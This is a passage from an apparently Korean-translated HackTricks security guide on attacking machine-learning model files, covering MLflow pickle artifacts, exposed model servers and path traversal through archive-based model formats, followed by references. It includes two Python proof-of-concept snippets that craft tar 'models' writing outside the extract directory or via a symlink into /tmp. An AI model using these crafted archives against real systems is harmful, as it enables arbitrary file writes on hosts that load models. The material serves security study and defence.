보안 평가 중에는 실행을 생성할 권한과 다른 실행에 속한 아티팩트를 덮어쓸 권한을 구분하세요. 인증 및 실행별 업데이트 권한을 검토하고, `python_model.pkl`의 예상치 못한 변경을 살펴보며, 모델 출처와 무결성을 실행 경계의 일부로 취급하세요. 현재 MLflow 코드는 `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` 설정도 지원하며, cloudpickle 데이터를 로드하는 대신 코드 기반 모델 아티팩트를 사용할 것을 권장합니다.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>노출된 모델 서버 및 ML 인프라

악성 모델을 로드하는 것만이 ML 인프라에서 코드를 실행하는 유일한 방법은 아닙니다. 작업 제출 API, 코드 검증 엔드포인트 및 셀프 호스팅 AI 서비스의 모델 레지스트리 풀링은 모델 파일 없이도 코드 실행으로 이어질 수 있습니다. [노출된 셀프 호스팅 AI 서비스](AI-Exposed-Self-Hosted-AI-Services.md)를 참조하세요.

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>모델을 통한 경로 순회

[**이 블로그 게시물**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)에서 설명했듯이, 다양한 AI 프레임워크에서 사용하는 대부분의 모델 형식은 아카이브를 기반으로 하며, 대개 `.zip`입니다. 따라서 이러한 형식을 악용해 경로 순회 공격을 수행하고, 모델이 로드되는 시스템에서 임의의 파일을 읽을 수 있습니다.<sup>[[16]](#references)</sup>

예를 들어, 다음 코드를 사용하면 로드될 때 `/tmp` 디렉터리에 파일을 생성하는 모델을 만들 수 있습니다:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

또는 다음 코드를 사용하면 로드될 때 `/tmp` 디렉터리를 가리키는 심볼릭 링크를 생성하는 모델을 만들 수 있습니다:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>심층 분석: Keras .keras 역직렬화와 가젯 탐색

.keras 내부 구조, Lambda 레이어의 RCE, 3.8 이하 버전의 임의 가져오기 문제, 수정 후 허용 목록 내 가젯 탐색에 대한 집중 가이드는 다음을 참조하세요:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [OffSec 블로그 – "CVE-2024-12029 – InvokeAI의 신뢰할 수 없는 데이터 역직렬화"](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [InvokeAI 패치 커밋 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Rapid7 Metasploit 모듈 문서](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – torch.load 보안 고려 사항](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [ZDI 블로그 – CVE-2025-23298: NVIDIA Merlin에서 원격 코드 실행 달성](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [ZDI 권고문: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Transformers4Rec 패치 커밋 b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [패치 전 취약한 로더 (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [악성 체크포인트 PoC (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [패치 후 로더 (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [허깅페이스 트랜스포머](https://github.com/huggingface/transformers)
- [12] [Unit 42 – 최신 AI/ML 형식 및 라이브러리를 통한 원격 코드 실행](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Hydra instantiate 문서](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Hydra 차단 목록 커밋 (RCE 경고)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – SQLi에서 RCE까지: LangGraph의 체크포인터 악용](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [아카이브 슬립 버그를 고가치 AI/ML 바운티로 연결하기](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Snyk 권고문 및 PyFunc 개념 증명 – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [MLflow 소스 – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [MLflow REST API – 아티팩트 다운로드 및 업로드 엔드포인트](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: 스마트 채용](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Binarly MLTracer 정적 스캐너 우회 분류 체계](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – MLTracer를 이용한 악성 모델 탐지](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [PyTorch 스토리지 `_load_from_bytes` 구현](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [CPython pickle `find_class` 호환성 매핑](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [CPython `_compat_pickle` 가져오기 매핑](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [PyTorch torch.load API](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Nginx HTTP 액세스 모듈: 첫 번째 일치 허용/거부 규칙](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
